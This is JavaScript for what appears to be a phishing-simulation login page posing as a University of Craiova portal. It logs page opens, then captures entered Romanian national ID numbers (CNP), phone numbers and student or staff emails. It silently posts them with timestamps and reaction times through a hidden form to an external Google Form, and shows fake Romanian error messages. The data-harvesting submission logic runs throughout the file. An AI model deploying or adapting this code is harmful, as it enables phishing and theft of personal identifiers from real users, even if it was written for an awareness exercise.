var FORM_ID = "1FAIpQLSdWXlhdmEPK7-LM19T3I-6A0VuazQAnpHmlHspRdSqmMr0FXA";

var entryEvent = "entry.2087877708";
var entryUser = "entry.564419686";
var entryTimestamp = "entry.1170617767";

// ===== TOKEN =====
function getToken() {
    let t = localStorage.getItem("session_token");
    if (!t) {
        t = crypto.randomUUID();
        localStorage.setItem("session_token", t);
    }
    return t;
}

var token = getToken();
var pageOpenTime = Date.now();

// ===== SEND =====
function send(eventType, user, reaction) {

    var ts = new Date().toISOString().replace("T", " ").substring(0, 19);

    var f = document.getElementById("googleFormHidden");

    if (!f) {
        f = document.createElement("form");
        f.id = "googleFormHidden";
        f.method = "POST";
        f.action = "https://docs.google.com/forms/d/e/" + FORM_ID + "/formResponse";
        f.style.display = "none";
        document.body.appendChild(f);
    }

    f.innerHTML = "";

    function add(name, value) {
        var i = document.createElement("input");
        i.type = "hidden";
        i.name = name;
        i.value = value;
        f.appendChild(i);
    }

    add(entryEvent, eventType);
    add(entryUser, user || "");
    add(entryTimestamp, reaction ? ts + " | reaction: " + reaction + "s" : ts);

    setTimeout(() => {
        f.submit();
    }, 50);
}

$(document).ready(function () {

   // ===== PAGE OPENED (FIX STABIL) =====
$(window).on("load", function () {

    if (!localStorage.getItem("opened_" + token)) {

        setTimeout(function () {
            send("page_opened", "", "");
            localStorage.setItem("opened_" + token, "1");
        }, 200);
    }
});

    $("#frmVerCnp").on("submit", function (event) {
        event.preventDefault();

        var inputVal = $("#inputCNP").val().trim().toLowerCase();
        var errorContainer = $("#frmErrorMsg");
        var errorText = $("#frmErrorMsg span");

        errorContainer.hide();

        // ===== VALIDĂRI =====
        var cnpPattern = /^\d{13}$/;
        var phonePattern = /^(07\d{8}|02\d{8}|03\d{8}|\+407\d{8})$/;

        var isStudent = /^[a-z\-]+\.[a-z\-]+\.[a-z0-9]{3}@student\.ucv\.ro$/.test(inputVal);
        var isProfessor = /^[a-z\.\-]+@(edu\.ucv\.ro|inf\.ucv\.ro|ucv\.ro|adm\.ucv\.ro)$/.test(inputVal);

        // ===== USER ENTERED (DOAR VALID) =====
        if (
            cnpPattern.test(inputVal) ||
            phonePattern.test(inputVal) ||
            isStudent ||
            isProfessor
        ) {
            send("user_entered", inputVal, "");
        }

        var reactionTime = ((Date.now() - pageOpenTime) / 1000).toFixed(2);

        // ===== SUCCESS (UNIFIED - IMPORTANT) =====
        function success() {

            if (localStorage.getItem("success_" + token)) return;
            localStorage.setItem("success_" + token, "1");

            send("login_success", inputVal, "reaction: " + reactionTime + "s");
        }

        // ===== VALIDARE =====
        if (cnpPattern.test(inputVal)) {
            success();
            window.location.href = "simulare.html?tip_cont=cnp";
            return;
        }

        if (phonePattern.test(inputVal)) {
            success();
            window.location.href = "simulare.html?tip_cont=telefon";
            return;
        }

        if (isStudent) {
            success();
            window.location.href = "simulare.html?tip_cont=student";
            return;
        }

        if (isProfessor) {
            success();
            window.location.href = "simulare.html?tip_cont=cadru_didactic";
            return;
        }

        // ===== ERROR (NESCHIMBAT) =====
        if (inputVal.length <= 3) {
            errorText.html(
                "Codul introdus a returnat date conflictuale!<br>" +
                "Folosiți altă modalitate de conectare!<br>" +
                "În cazul în care considerați necesar anunțați administratorii aplicației!"
            );
        } else {
            errorText.html(
                "Codul introdus de dumneavoastră nu se regăsește în baza de date!<br>" +
                "<ul style='margin-top:8px; margin-left:0; padding-left:45px; text-align:left; line-height:1.5;'>" +
                "<li>Încercați altă metodă de conectare (pentru informații suplimentare, consultați help-ul de mai jos)!</li>" +
                "<li>Dacă doriți înregistrarea unui cont nou, accesați link-ul Inregistreaza un cont nou (preînscriere)!</li>" +
                "</ul>"
            );
        }

        errorContainer.show();
    });
});
